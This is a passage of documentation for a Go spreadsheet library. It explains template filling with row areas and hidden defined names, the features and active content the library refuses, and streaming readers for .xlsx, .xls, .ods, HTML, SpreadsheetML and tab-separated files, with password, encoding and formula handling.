- Fill the areas in the order of the sheets: first the tab order, then from the top to the bottom of each sheet. If you write to an earlier area after a later area, the writer fails with `TemplateAreaOrder`.
- Each area moves everything below it. The rows of the area `costs` start at row 8 plus the extra rows of the area `sales`. The references follow.
- An area that gets no rows keeps its template row. See [No rows](#no-rows).
- With one area, `TemplateWriter.WriteObjects` works as before. With more areas, it fails with `TemplateBadArea`. Use `Area(name)`.
- Areas on two sheets work. Areas side by side in the same rows do not work (`TemplateBadArea`).
- `template.Areas()` lists the areas (name, sheet, row, first column, last column, keys) when the markers alone decide them. It is empty when the areas depend on `Values`. It is also empty for a template with named areas and a plain `{{key}}` row. The plain row can be a single value.
- `template.Markers()` lists each `{{key}}` cell as `TemplateMarkerInfo{Key, Area, Sheet, Cell}`, for example `{Key: "items.price", Area: "items", Sheet: "Data", Cell: "C5"}`. `Area` is the text before the first dot, or an empty string. The list never depends on `Values`. Use it when `Areas()` is empty. The number of markers has a limit. See [Limits](#limits).

#### A total above the data

The library streams only the sheets that have an area. It writes such a sheet from the top to the bottom, and at that time it does not know how many rows you write. This is true for three kinds of formula:

- a total above the area, such as `=SUM(D6:D6)` in row 3
- a formula on a sheet with an area that refers to a later area
- a formula in the area row that refers to a row below the area, such as `=D6/$D$7`

The library writes these formulas with hidden names.

The library writes a hidden name in place of each reference that depends on the number of rows. It writes `=SUM(_fill_1)`. After the last area, it adds the definition to the workbook: `<definedName name="_fill_1" hidden="1">'Data'!$D$6:$D$1005</definedName>`. Excel and LibreOffice calculate the formula as a normal formula. The formula bar shows `=SUM(_fill_1)`. The name is hidden in the Name Manager.

- A reference in the area row must have an absolute row (`$D$7`) when it refers to a row below the area. A relative reference such as `D7` would need a different name for each new row. The library refuses it with `TemplateUnsupportedFeature`, at `OpenTemplate` or, when the areas depend on `Values`, at `NewWriter` or `CreateFile`.
- A formula below the area, and in other parts (charts, tables, defined names), has no hidden name. A formula on a sheet without an area has no hidden name either, also when it refers to an area. The library rewrites these sheets and parts at the end, with the final row numbers.
- The library uses the names `_fill_1`, `_fill_2` and so on. A template that has names like this gets higher numbers. Equal references share one name. The number of hidden names has a limit. See [Limits](#limits).
- The library does not write the results of formulas. It drops the calculation chain (`xl/calcChain.xml`) with its content type and its relationship, and it sets `fullCalcOnLoad` in the workbook. Excel and LibreOffice calculate all formulas when a person opens the file. Excel then asks to save the file when the person closes it.
- The output has no old result of a formula. The library removes the stored result and the stored type of each formula cell. This is true for the sheet of the area and for each other sheet that has a formula. It does this on each fill. It also does this when you write 0 or 1 rows. A reader gets no value for a formula cell, and never the value that the template had. The library copies a sheet without a formula as it is.
- In a cell formula or a defined name, a reference to one cell in the area row does not grow. Write `SUM(E5:E5)`. `SUM(E5)` does not grow.

#### What the library moves

The area adds rows. The library edits only what these rows change:

| Part | What happens |
|---|---|
| Rows and cells below the area | They move down. Their formulas follow. |
| Formulas on all sheets, defined names, print areas | A reference to a row below the area moves. A range that holds the area row grows. |
| Merged cells | They move. A merge in the area row repeats in each new row. |
| Tables | The `ref` grows. The formulas of the columns follow. |
| Conditional formats, data validations, filters, hyperlinks, row breaks | They move and grow with the area. |
| Charts | The ranges grow. In the data of a series (values, categories, x, y and bubble size), one cell in the area row grows too. Excel writes the series of a table with one data row as one cell. The name of a series does not grow. The library removes the cached values of each series that reads a sheet with an area. |
| Pictures and charts below the area | They move down and keep their size. |
| The calculation chain | The library drops it. Excel makes it again. |
| Everything else (themes, pictures, shared strings, other sheets) | The library copies the compressed bytes. It does not inflate them. |

The library refuses a template when it cannot move something. So it never writes a file with a wrong reference. The error is `TemplateUnsupportedFeature`, and the message says what and where. These are the refused features:

- a 3-D reference such as `SUM(Sheet1:Sheet3!A1)` that includes the sheet of an area
- an array formula over more than one cell in the area row
- the attribute `vm` or `cm` (a rich value or a dynamic array) in a cell of the area row
- a data table (what-if analysis, a formula with `t="dataTable"`) on the sheet of an area
- a comment or a threaded comment at or below the area row
- a sparkline at or below the area row
- a query table
- a relationship of the sheet of an area to a pivot table, a query table, an OLE object or a form control (`pivotTable`, `queryTable`, `oleObject`, `ctrlProp`, `control` or `activeXControl`)
- an `oleObjects` or `controls` element on the sheet of an area
- a `scenarios` or `dataConsolidate` element on the sheet of an area
- a pivot cache that reads the sheet of an area
- a chart of a new type (waterfall, histogram, funnel, map) that reads the sheet of an area
- a second, empty `<mergeCells/>` element on the sheet of an area when the fill adds merges
- a conditional format or a validation with a relative reference to an area on a later sheet. Excel moves a relative reference for each cell of the range, but the library can write only one hidden name. Use an absolute reference, or put the area on an earlier sheet.
- a formula in the area row with a relative reference to a row below the area. Use an absolute reference.
- a row with `Header: true` in the rows that you write. The header is in the template.

A vertical merge that crosses the area row fails with `TemplateBadArea`. A table, or a range in an extension of the sheet, that would lie below the last row after the rows move fails with `CodeLimit`.

The library does not move a reference that you write as text, for example in `INDIRECT("D6")` or in the text of a cell. It does not move the references of `OFFSET` either. Excel does not move these references. After the rows move, such a formula can point to another cell. Use a normal reference, or a defined name.

A template with a zip entry name that is not valid UTF-8 fails with `CodeBadZip`. The message shows the name with the bad bytes replaced by U+FFFD. It shows at most the first 80 characters of the name. Save the file again in Excel.

Other refusals: a file with macros (`.xlsm`, `.xltm`) fails with `TemplateMacros`. A template with active content fails with `TemplateActiveContent`. The library reads all relationship parts of the file (`*.rels`), also those of charts, drawings and the package. Active content is:

- external links, OLE objects, ActiveX and form controls, data connections and query tables
- Excel 4.0 macro sheets, dialog sheets and web extensions (task panes)
- each relationship with `TargetMode="External"`, for example a linked picture or the external data of a chart. A hyperlink to a web page or a file is the only external relationship that the library allows. The one other exception is a picture link with a `cid:` target (a leftover of a pasted email): it cannot reach the network or a file. The picture does not show, as in the template.

The library compares the relationship types without regard to the letter case. Such a file can read other files or call other computers when a person opens the output. Set `TemplateOptions.AllowActiveContent` to `true` when you trust the template. The library then copies these parts as they are.

A cell that has its `<v>` value before its `<f>` formula fails with `CodeBadXML` when you open the template. The message names the cell and the sheet. Excel writes the formula first. Save the template again in Excel.

A template with a part that is not well formed XML fails with `CodeBadXML` when you open the template. The message names the part. An end tag must name the open element. A name must be valid: it has at most one colon, and not at the start or at the end (`a:b:c` fails, as `<0>` does). A name uses only the name characters of XML 1.0 Fifth Edition (`a$b` and `a×b` fail). A prefix must have a binding in scope. If it does not, the message is `<part> has an element or attribute with a prefix that is not bound`. A part has one root element. Text cannot be outside the root element. An element cannot have the same attribute twice. A part with bytes that are not UTF-8 gives the text `<part> is not valid XML: the part has bytes that are not UTF-8`. A part with a character that XML does not allow (U+0000 to U+0008, U+000B, U+000C, U+000E to U+001F, U+FFFE or U+FFFF) gives the text `<part> is not valid XML: the part has a character that XML does not allow`. A reference must be one of the 5 named references or the number of a character that XML allows (`&#1;` and `&nbsp;` fail). A `<` in an attribute value and the characters `]]>` in text also fail with `CodeBadXML`. So do two hyphens together in a comment and a processing instruction with a name that is not valid. An XML declaration must be at the start of the part, and its encoding must be UTF-8. A namespace declaration cannot bind a prefix to an empty name (`xmlns:p=""`), and it cannot use the reserved prefixes and names of XML. Two attributes with the same namespace and the same local name also fail. Two attributes must have white space between them. A numeric reference can have at most 6 hexadecimal or 7 decimal digits. XML allows more leading zeros, but no file in our test corpus has them. The first problem in the part gives the text. The two checks of the prefixes of a start tag run at the end of the tag. A damaged zip entry gives `CodeBadZip`, also when its XML is wrong. When the read goes past a limit first, it stops there and gives `CodeLimit`. Only the template path does these checks. The readers do not change. A worksheet also needs the end of its `sheetData`, and it cannot have a `row` after it. A template can use a prefix for its elements (`<x:row>`). The library writes its elements with the prefix of the main namespace. If no prefix in scope is bound to the main namespace, the open fails with `CodeBadXML`. Save the template again in Excel. At open, the library checks only the parts that it reads. These are the content types, the relationships, the workbook and the worksheets. It also reads the styles, the shared strings, the tables, the charts and the drawings. It also reads the pivot cache definitions, and the comments and threaded comments of a sheet with an area. It copies each other part, such as a theme or a file in `docProps`, as it is. If the XML of such a part is bad in the template, it is also bad in the output.

The template can also fail with a `*ReadError` for other reasons. Two examples are a wrong password and a file that is not an `.xlsx` file.

#### Call the writer in the right way

These rules are for the code that calls a `TemplateWriter`:

- **One call at a time.** Call the write methods and `Close` from one goroutine, one at a time. The writer has no lock that can block. A write call or `Close` that starts while another call of the writer runs returns an error with the text "the template writer is busy" (`errWriterBusy`). This is also true in a callback of the writer: the iterator of `WriteObjectSeq` and the `Logger`. The `Logger` runs with no lock held.
- **Counters.** `RowCount` and `RemainingRows` are safe at any time, also from a callback.
- **Stop.** `Abort(cause)` is safe from any goroutine and from any callback. It does not wait for a call that runs. With `Async`, and when no call runs, it waits until the current `Write` of the output returns. Thus the output gets no bytes after `Abort`. It stops the writer. It also closes an output that has `CloseWithError`, such as an `*io.PipeWriter`, so a write call that waits on that output returns. A write call that runs at that time stops the writer, removes the temporary file and returns an error. `Close` reports success or the error of the stop, never both. The output can still change until `Close` returns. Go cannot stop a write that waits on an output with no `CloseWithError`. To stop it, close that output yourself.
- **The file.** A fill that stops or fails leaves an old file as it is. The new file is at the path only after `Close`. See [The output file](#the-output-file). The output cannot be the template file. `CreateFile` then returns a `*ReadError` with `CodeIO` and does not change the template.
- **A panic.** A panic in the iterator of `WriteObjectSeq` aborts the writer. The file handle closes and the new file goes away. Then the panic goes on.
- **After the end.** After `Close` or `Abort`, the write methods and `Close` return a `*ReadError` with `CodeClosed`. `Abort` after `Close` does nothing. `template.Close()` stops each open writer. An old output file does not change.

#### Memory

The memory does not grow with the number of rows. The library holds the template row, the list of hidden names, one block of rows and the small tables of the template. See [Limits](#limits).

### Read files

The reader streams an `.xlsx` file, an `.xls` file, an `.ods` file, an HTML table file, a SpreadsheetML 2003 file or a tab-separated text file. It gives one row at a time. Memory does not grow with the number of rows. The reader finds the format from the first bytes of the file, not from its name. See [Read an .xls file](#read-an-xls-file), [Read an .ods file](#read-an-ods-file) and [Read HTML tables, SpreadsheetML and tab-separated text](#read-html-tables-spreadsheetml-and-tab-separated-text).

```go
for row, err := range xlsx.ReadRows("in.xlsx", xlsx.ReadOptions{Sheet: xlsx.SheetByName("Orders")}) {
	if err != nil {
		return err
	}
	fmt.Println(row.Number, len(row.Values))
}

for order, err := range xlsx.ReadObjects("in.xlsx", xlsx.ReadOptions{}) {
	if err != nil {
		return err
	}
	name, _ := order.Get("Name")
	fmt.Println(name)
}

workbook, err := xlsx.OpenWorkbook("in.xlsx")
if err != nil {
	return err
}
defer workbook.Close()
for _, sheet := range workbook.Sheets() {
	for row, err := range workbook.Rows(xlsx.ReadOptions{Sheet: xlsx.SheetByIndex(sheet.Index)}) {
		if err != nil {
			return err
		}
		fmt.Println(sheet.Name, row.Number)
	}
}
```

The signatures:

```go
func ReadRows(path string, options ReadOptions, open ...OpenOption) iter.Seq2[ReadRow, error]
func ReadObjects(path string, options ReadOptions, open ...OpenOption) iter.Seq2[ReadObject, error]
func OpenWorkbook(path string, options ...OpenOption) (*Workbook, error)
func OpenWorkbookReader(source io.ReaderAt, size int64, options ...OpenOption) (*Workbook, error)
func OpenWorkbookStream(source io.Reader, options ...OpenOption) (*Workbook, error)
func WithMaxUncompressedBytes(limit int64) OpenOption
func WithMaxSourceBytes(limit int64) OpenOption
func WithMaxTextBytes(limit int64) OpenOption
func WithMaxTextChars(limit int64) OpenOption
func WithMaxCells(limit int64) OpenOption
func WithEncoding(label string) OpenOption
func (w *Workbook) Format() string
func (w *Workbook) Sheets() []SheetInfo
func (w *Workbook) Rows(options ReadOptions) iter.Seq2[ReadRow, error]
func (w *Workbook) Objects(options ReadOptions) iter.Seq2[ReadObject, error]
func (w *Workbook) Close() error
func Collect[T any](rows iter.Seq2[T, error], maxRows int) ([]T, error)
```

`Sheets` gives a `SheetInfo` for each sheet, in tab order: `Name`, `Index`, `State` and `Type`. `Type` is `SheetWorksheet`, `SheetChartsheet` or `SheetOther`. `SheetOther` is a macro sheet, a dialog sheet or a sheet that has no part in the file. A sheet of an HTML, SpreadsheetML or tab-separated file is a worksheet. `Rows` of a sheet that is not a worksheet causes `CodeUnsupported`.

`OpenWorkbookReader` reads from a file or from bytes in memory (`bytes.NewReader`). The caller owns the source. `OpenWorkbookStream` copies the stream to a temporary file and reads that file. `Format()` gives `"xlsx"`, `"xls"`, `"ods"`, `"html"`, `"spreadsheetml"` or `"tsv"`. `Close` removes the temporary file. The open call also removes the file when it fails. The temporary file uses disk, not memory.

A `break` in the loop closes the zip entry. `ReadRows` and `ReadObjects` close the file when the loop ends, breaks or fails. A `Workbook` keeps its file until `Close`. The reader starts no goroutine. To put rows into a slice, use [`Collect`](#collect-a-small-sheet) with a limit. Without a limit, memory grows with the file. Several loops can read one `Workbook` at the same time.

A `ReadRow` has `Number` (the Excel row number, from 1) and `Values`. Index 0 of `Values` is column A. Each row has a new `Values` slice, so you can keep it. A row has no empty cells at its end.

`ReadObject` has `Number`, `Keys`, `Values`, `Get(key)` and `Map()`. `Keys` and `Values` have the order of the header. All rows share the `Keys` slice. Do not change it. An empty header gives the column letter, for example `C`. A duplicate header gives `name_2`, `name_3`. Cells after the last header are not in the object. The reader skips rows before the header and rows with no value.

The reader uses one `Value` type for each cell. See [Values](#values).

#### Collect a small sheet

`Collect` reads an iterator of `ReadRows`, `ReadObjects`, `Workbook.Rows` or `Workbook.Objects` into a slice. The whole result stays in memory, so use it for a small sheet.

```go
rows, err := xlsx.Collect(xlsx.ReadRows("rates.xlsx", xlsx.ReadOptions{}), 0)
if err != nil {
	return err
}
fmt.Println(len(rows), "rows")

orders, err := xlsx.Collect(xlsx.ReadObjects("orders.xlsx", xlsx.ReadOptions{}), 5000)
if err != nil {
	return err
}
fmt.Println(len(orders), "orders")
```

```go
func Collect[T any](rows iter.Seq2[T, error], maxRows int) ([]T, error)
```

Rules:

- `maxRows` is the most rows that `Collect` returns. 0 gives the default of 100,000. A negative value, or a value above 1,048,576, is an error.
- If the sheet has more rows than `maxRows`, `Collect` stops the read at once. `ReadRows` and `ReadObjects` close the file and remove their temporary files. `Collect` returns a `*ReadError` with the code `CodeLimit`. The message tells you to set a higher `maxRows`, or to use a range loop.
- A read error stops `Collect`. It returns the error and no rows.
- Each row has its own `Values` slice, so the slice is safe to keep.
- `Collect` holds about 300 bytes for each row of 4 cells. 100,000 rows use about 30 MB.
- A `Workbook` that you open yourself stays open. Close it with `Close`.

#### A small lookup sheet and a large data sheet

A workbook often has a small sheet with a list of codes and names, and a large sheet with the data. Collect the small sheet into a map. Then range over the large sheet from the same workbook. The workbook opens one time, and the large sheet stays out of memory.

```go
workbook, err := xlsx.OpenWorkbook("catalog.xlsx")
if err != nil {
	return err
}
defer workbook.Close()

products, err := xlsx.Collect(workbook.Objects(xlsx.ReadOptions{Sheet: xlsx.SheetByName("Products")}), 0)
if err != nil {
	return err
}
names := make(map[string]string, len(products))
for _, product := range products {
	code, _ := product.Get("Code")
	name, _ := product.Get("Name")
	codeText, _ := code.AsText()
	nameText, _ := name.AsText()
	names[codeText] = nameText
}

for row, err := range workbook.Rows(xlsx.ReadOptions{Sheet: xlsx.SheetByName("Orders")}) {
	if err != nil {
		return err
	}
	if len(row.Values) == 0 {
		continue
	}
	code, _ := row.Values[0].AsText()
	fmt.Println(row.Number, names[code])
}
```

The first loop holds only the small sheet. The second loop reads one row at a time, as before.

#### Read a file in another encoding

A Shift_JIS, GBK, Big5, EUC-KR or ISO-8859-2 file often has no declaration. Pass `WithEncoding`. A byte order mark still wins.

```go
for row, err := range xlsx.ReadRows("orders-jp.txt", xlsx.ReadOptions{}, xlsx.WithEncoding("shift_jis")) {
	if err != nil {
		return err
	}
	fmt.Println(row.Number, len(row.Values))
}
```

An HTML file with `<meta charset="shift_jis">` and a SpreadsheetML file with an XML declaration need no option. The option has no effect on `.xlsx`, `.xls` and `.ods` files. A label that the reader does not know is an error at once, from the open call. See [Text encodings](#text-encodings).

#### Read an .xls file

An `.xls` file is an Excel 97-2003 file (BIFF8). `OpenWorkbook`, `OpenWorkbookReader`, `OpenWorkbookStream`, `ReadRows` and `ReadObjects` open it with the same code as for an `.xlsx` file. The reader looks at the first bytes of the file and ignores the name, so a file with the wrong extension works. An `.xls` file gives the same values as the same workbook saved as `.xlsx`.

- The reader gives the same `Number` and the same `BlankRows` rows as for `.xlsx`.
- The reader does not load the file. It reads the compound file with positional reads, so a path or an `io.ReaderAt` needs no copy.
- `Sheets` lists worksheets, chart sheets and macro sheets in tab order. The field `Type` of each entry tells which. `Rows` of a chart sheet or a macro sheet causes `CodeUnsupported`. The reader does not list VBA modules.
- Excel 5.0 and 95 files (BIFF5) cause an error. See [Errors](#errors). For a file with a password, see [Open a file with a password](#open-a-file-with-a-password).
- Excel writes the cells of an `.xls` sheet in blocks of 32 rows. Other programs can write them in another order. The reader sorts a window of rows. A file that needs a larger window causes `CodeUnsupported`. Open the file in Excel and save it again.
- A string with a lone UTF-16 surrogate gives U+FFFD. JavaScript keeps it.

`XlsToXlsx` makes an `.xlsx` file from an `.xls` sheet. See [From .xls to .xlsx](#from-xls-to-xlsx).

#### Open a file with a password

Give `WithPassword` to the call that opens the file.

```go
func readProtected(path, password string) error {
	for row, err := range xlsx.ReadRows(path, xlsx.ReadOptions{}, xlsx.WithPassword(password)) {
		if err != nil {
			return err
		}
		fmt.Println(row.Number, len(row.Values))
	}
	return nil
}
```

- **Calls.** `ReadRows`, `ReadObjects`, `OpenWorkbook`, `OpenWorkbookReader`, `OpenWorkbookStream`, `OpenTemplate`, `OpenTemplateReader` and `OpenTemplateStream` take the option. A conversion takes it in the field `Open` of its options.
- **Files.** An `.xlsx` file with AES encryption (Excel 2007 and later, LibreOffice). An `.xls` file with RC4 encryption. An `.ods` file with a password does not open.
- **Errors.** Without a password, the code is `CodeEncrypted`. With a wrong password, the code is `CodeWrongPassword`. No error message shows the password.
- **Password.** It has 1 to 255 UTF-16 units. The library does not normalize it. An empty or longer password is an error from the open call. A file without a password ignores the option.
- **Files with no password to open.** Excel can encrypt a file with a fixed password, for example to protect the structure of a workbook. Such a file opens without the option.
- **Data.** The library decrypts while it reads. No decrypted byte goes to the disk, and the package is not held in memory. For a stream, the temporary file holds the encrypted bytes.
- **Integrity.** A file of Excel 2010 or later has a check value. The library verifies it before the first row. A damaged or changed file causes `CodeBadZip`. Excel 2007 files and `.xls` files have no check value.
- **Output.** The password of the input does not go to the output. A conversion or a template fill writes a plain file, unless you set the password of the output. See [Write a file with a password](#write-a-file-with-a-password).

#### Read an .ods file

An `.ods` file is an OpenDocument spreadsheet, for example from LibreOffice Calc. The same functions read it, with the same flat memory. The reader also opens a template file (`.ots`).

- **Values.** The type of each cell is in the file. Numbers, currencies and percentages are a number (50% is `0.5`). Dates are a date, or the Excel serial number with `SerialDates`. The reader gives the exact value, not the text that the program shows. An error cell gives its text, for example `#DIV/0!`.
- **Durations.** The reader uses the style of the cell, as for an `.xlsx` file. A time cell with a format such as `[HH]:MM:SS` gives the number of days, so 36 hours is `1.5`. A time cell with another format, or with no style, gives a date.
- **Text.** Paragraphs in a cell have a line feed between them. The reader keeps spaces as they are in the file. White space with a line break or a tab in the XML text becomes one space. Notes, shapes and pictures are not read.
- **Repeated cells and rows.** The format stores equal cells and equal rows one time, with a number. The reader gives each row. Repeated empty cells and rows cost nothing. A small file can hold millions of filled rows, so `WithMaxCells` applies to each row that you get.
- **Formulas.** The reader gives the saved results, also with `Formulas: true`. The formulas of `.ods` have another syntax than Excel.
- **External links.** LibreOffice keeps copies of tables from other files in an `.ods` file. These tables are not in `Sheets`.
- **Many sheets.** All sheets are in one part of the file. To read a late sheet, the reader inflates the sheets before it. If this becomes too much work, the reader writes the part one time to a temporary file in `os.TempDir()`. `Close` removes it. `ReadRows` and `ReadObjects` close the workbook for you.
- **Not checked.** If the attributes of a cell give its value, the reader does not check the text in that cell. A bad reference in that text is not an error.
- **Not supported.** An `.ods` file with a password causes `CodeEncrypted`. Flat `.fods` files, OpenOffice.org 1.x files (`.sxc`) and other OpenDocument types cause `CodeUnsupported`. The library does not write `.ods` files. `OpenTemplate` takes only Excel files.

#### Read HTML tables, SpreadsheetML and tab-separated text

Many bank, ERP and SAP programs save a report with the name `.xls`. The file is an HTML table, a SpreadsheetML 2003 file (Excel "XML Spreadsheet 2003") or tab-separated text. The same functions open these files. The reader finds the format from the first bytes, so the name does not matter. `Format()` gives `"html"`, `"spreadsheetml"` or `"tsv"`.

```go
workbook, err := xlsx.OpenWorkbook("bank-statement.xls", xlsx.WithMaxSourceBytes(50<<20), xlsx.WithMaxCells(10_000_000))
if err != nil {
	return err
}
defer workbook.Close()
for _, sheet := range workbook.Sheets() {
	fmt.Println(sheet.Name)
}
for row, err := range workbook.Rows(xlsx.ReadOptions{NoTypes: true}) {
	if err != nil {
		return err
	}
	fmt.Println(row.Number)
}
```

**Encodings.** The reader reads the encodings of the [Text encodings](#text-encodings) table. The order is: byte order mark, then `WithEncoding`, then the `<meta charset>` of HTML or the `encoding` of the XML declaration, then the sniff of the bytes. The labels `iso-8859-1`, `latin1` and `us-ascii` mean windows-1252, as in a browser. UTF-32, `iso-2022-jp` and other encodings cause `CodeUnsupported` with the name of the encoding. Without a declaration, XML is UTF-8. HTML and tab-separated text with no declaration are UTF-8 when the first 65,536 bytes are valid UTF-8. Else they are windows-1252. A bad sequence of bytes becomes U+FFFD, with the same count as `Buffer.toString('utf8')` in Node.js. A UTF-16 or multi-byte file goes through one pass to UTF-8 text. The text stays in memory when the file is 1 MiB or less. Else it goes to a temporary file. A single-byte file makes no file.

**HTML.**

- Each `<table>` is one sheet. The sheets are `Table1`, `Table2` and so on. A table in a cell is its own sheet. Its text is not in the outer cell.
- The reader knows `colspan`, `rowspan`, `<thead>`, `<tbody>`, `<tfoot>`, `<th>` and `<caption>`. A `colspan` stops at 1,000 and a `rowspan` stops at 65,534. A table in a table with no cell between them is a sibling. An unclosed `<td>`, `<tr>` or `<table>` closes by itself, as in a browser.
- `<br>` is a line break in the same cell. The start tag and the end tag of `<p>`, `<div>` and `<li>` also end the line in a cell that has text. White space and `&nbsp;` collapse to one space.
- The reader knows the 2,231 named references of the WHATWG HTML Standard, such as `&le;`, `&ge;`, `&euro;`, `&rArr;` and `&NotNestedGreaterGreater;`. Names are case sensitive. The 106 legacy names also work without a semicolon (`&amp`, `&copy`, `&AMP`). If a name has no match, the reader uses the longest legacy name in front of it, so `&notit;` gives `¬it;`. In an attribute value, a legacy name without a semicolon stays as text when a letter, a digit or `=` follows it. A numeric reference works with or without a semicolon (`&#169`, `&#x41`). `&#0;`, a surrogate and a value above U+10FFFF give U+FFFD. The values 128 to 159 are windows-1252 characters. An unknown name stays as text. A reference expands one time. Write `&amp;amp` for the text `&amp`.
- A `<` at the end of the file is text. A reference on the border of two blocks of the file gives the same text as a reference inside one block.
- The reader skips comments, declarations, `<script>`, `<style>`, `<textarea>`, `<title>` and `<plaintext>`. It never loads an image, a style sheet, a script, a frame or another file.
- A file that ends inside a comment, a declaration, a `<script>` or `<style>` element, a `<plaintext>` element or a quoted attribute value causes `CodeBadXML`. The reader does not drop the rest of the file in silence.
- The hidden last row that Excel writes under `<![if supportMisalignedColumns]>` (`height=0`, `display:none` and only empty cells) is not a row.
- The main page of an Excel "Web Page" save has frames and no data. It causes `CodeUnsupported`. Open `sheet001.htm` in the folder next to it. That file has the text of the cells as Excel formats it, such as `15/03/2021`.

**SpreadsheetML 2003.** The reader knows `ss:Index`, `ss:Span` and `ss:MergeAcross`. It knows the date system, hidden and very hidden sheets, and rich text. It knows the number formats of styles with their `ss:Parent` chain (16 steps at most). It reads the types `Number`, `String`, `Boolean`, `DateTime` and `Error`. A formula cell gives its saved value. A `DateTime` or a `Number` with a duration format such as `[h]:mm` in its style gives the number of days. A `DateTime` before 1900 stays text, but 1899-12-30 and 1899-12-31 hold a time only. A DOCTYPE or an entity declaration causes `CodeBadXML`. The reader has no entity table, so a billion laughs file has nothing to expand.

**Tab-separated text.** The file has one sheet, `Sheet1`. A quoted field can hold a tab and a line break. An empty line is an empty row. Comma-separated and semicolon-separated text with an `.xls` name causes `CodeUnsupported`, and the message names `CSVToXlsx`.

##### Typing of HTML and tab-separated cells

HTML tables and tab-separated text have no cell types. By default the reader gives types by these rules. Set `ReadOptions.NoTypes` to get text in each cell.

| Text | Value |
|---|---|
| `TRUE` or `FALSE` | A boolean |
| `12`, `-1,234.56`, `0.5` | A number, when it has 11 digits or fewer |
| `007`, `0012345678901234`, `123456789012` | Text. A leading zero and more than 11 digits stay text, so an account number is safe. |
| `1.234,56`, `12%`, `(1,234.56)`, `Rp 1.000`, `1.2346E+12` | Text |
| `2021-03-15`, `2021-03-15 13:30`, `2021-03-15T13:30:15.5` | A date (`SerialDates` gives the text) |
| `2021-03-15T13:30:15Z`, `2021-03-15T13:30+02:00` | A date. The clock time of the `Date` is the UTC time of the text. Only an uppercase `Z` counts, and only after a time. |
| `2021-03-15+02:00`, `2021-03-15T13:30+24:00` | Text |
| `15/03/2021` | Text, because the order of day and month is not clear |

The Excel attributes win over these rules: `x:num`, `x:str`, `x:bool` and `x:err`. So do the CSS properties `mso-number-format` and `vnd.ms-excel.numberformat` in a `style` attribute and in a `<style>` element. The format `@` keeps the text. A date format with `x:num` gives a date. The inline style wins over the class, and the class wins over `td` and `th`.

`XlsToXlsx` and the conversions to CSV and JSON read these formats too. See [Convert files](#convert-files).

#### Read formulas

By default, a formula cell gives its saved result. With `Formulas: true` in `ReadOptions`, each formula cell of `Rows`, `Objects`, `ReadRows` and `ReadObjects` gives a value of the kind `ValueFormula`. Other cells do not change.

```go
for row, err := range xlsx.ReadRows("in.xlsx", xlsx.ReadOptions{Formulas: true}) {
	if err != nil {
		return err
	}
	for column, value := range row.Values {
		if formula, ok := value.AsFormula(); ok {
			fmt.Println(row.Number, column, formula.Formula, formula.Result.Kind())
		}
	}
}
```

`AsFormula` gives a `FormulaValue` with these fields:

| Field | Meaning |
|---|---|
| `Formula` | The formula text in A1 notation, with no leading `=`, for example `SUM(B2:B9)`. The text is in en-US form: function names in English and `,` between arguments. |
| `Result` | The saved result, typed as without the option: text, number, boolean, date or an error text. It is empty when the file has no saved result. |
| `Array` | Only for an array formula: the range, for example `C2:C4`. The formula is in the top left cell of the range. The other cells of the range give plain values. |

These formats give formulas:

| Format | Formula text |
|---|---|
| `.xlsx` | Plain, shared and array formulas. The reader makes the text of each shared dependant. A cell of a data table gives its result only. |
| SpreadsheetML 2003 | `ss:Formula` in R1C1 notation. The reader converts it to A1 for the real row and column of the cell. `ss:ArrayRange` gives `Array`. |
| `.xls`, `.ods`, HTML, tab-separated text | These formats accept the option and give plain values, as before. |

Rules:

- A shared formula is one master cell and many cells that use its text. The reader moves each relative reference to the row and column of the cell. A reference with `$` does not move. Text in quotes and the name in `INDIRECT("A1")` are text, so they do not move. This is the same as Excel.
- The reader keeps the master of each shared formula until its last row, so memory stays flat. It keeps 65,536 masters and 32 MiB of formula data at most. It counts 320 bytes for each master and 24 bytes for each reference. It also counts the larger of two sizes: the UTF-8 length of the text, or 2 bytes for each UTF-16 unit. A master of CJK text counts 3 bytes for each character. It copies the text of each master, so a master does not keep a block of the input.
- A formula has 8,192 characters at most in `.xlsx` and 32,768 characters in SpreadsheetML (R1C1 text). This also applies to the text of a shared dependant after the shift. The writer cannot write a longer formula, and Excel cannot open one. The unit is the UTF-16 code unit, as in the npm package.
- The formula text counts against `WithMaxTextBytes` or `WithMaxTextChars`, and against the 64 MiB text limit of one row. The shifted text of a dependant counts for the row limit. A row of 16,384 dependants cannot use more than 64 MiB.
- The reader gives each row to your loop at once. It does not queue rows. Thus shared formulas that expand to long text cannot fill the memory. The npm limit of 4,194,304 characters for a queue is not needed here.
- An array range must be a cell or a range such as `C2:C4`, with the formula in its top left cell. It must have 1,048,576 cells at most. A range cannot overlap another array range. A formula cannot be inside the range of another array formula. A file that breaks one of these rules causes `CodeBadValue`, because Excel changes such a file when it opens it.
- A shared formula without a master before it, a bad `ref`, a bad shared index and a bad array range cause `CodeBadValue`. Past a limit, the reader stops with `CodeLimit`.
- `Objects` and `ReadObjects` use the result of a formula cell in the header row as the key.
- `XlsxToCSV`, `XlsxToJSON` and `XlsToXlsx` never read formulas, also when you set `Formulas`. They write the saved results, as before. The command line tool has no option for formulas.

##### Write the formulas again

`WriteRows` and `WriteObjects` accept a formula value. Use `Cell{Value: value}`, or put a `FormulaValue` in the object. The writer writes a live formula with its saved result. A read, then a write of the same values keeps the formulas.

```go
for row, err := range xlsx.ReadRows("in.xlsx", xlsx.ReadOptions{Formulas: true}) {
	if err != nil {
		return err
	}
	cells := make([]xlsx.Cell, len(row.Values))
	for column, value := range row.Values {
		cells[column] = xlsx.Cell{Value: value}
	}
	if err := writer.WriteRows([]xlsx.Row{{Cells: cells}}); err != nil {
		return err
	}
}
```

Make a formula value yourself with `Formula(text)`, `WithResult(result)` and `WithArray(range)`. `Value()` gives the `Value` for `Cell.Value`.

```go
{Value: xlsx.Formula("SUM(B2:B9)").WithResult(xlsx.Number(42)).Value()}
{Value: xlsx.Formula("A2:A4*2").WithResult(xlsx.Number(2)).WithArray("C2:C4").Value()}
```

- The writer writes each shared formula as a plain formula in each cell.
- An array formula needs `Array`. The writer writes `t="array"` and the range on the cell. The range is a cell or a range such as `C2:C4`. It must be in the sheet and have 1,048,576 cells at most. The formula must be in the top left cell of the range. Write the other cells of the range yourself, with plain values only. The writer refuses a range that overlaps an open array range, and a formula inside an open array range. It keeps one number for each column (64 KiB at most) to check this.
- A cell cannot have a formula value and `Cell.Formula`. Use one of them.
- A formula value with a text result is text. The writer does not change a text such as `42` to a number, also with `DetectNumbers`. A result such as `#N/A` makes an error cell (`t="e"`).
- A formula that you write has 8,192 characters at most.

##### Formulas from a file you do not trust

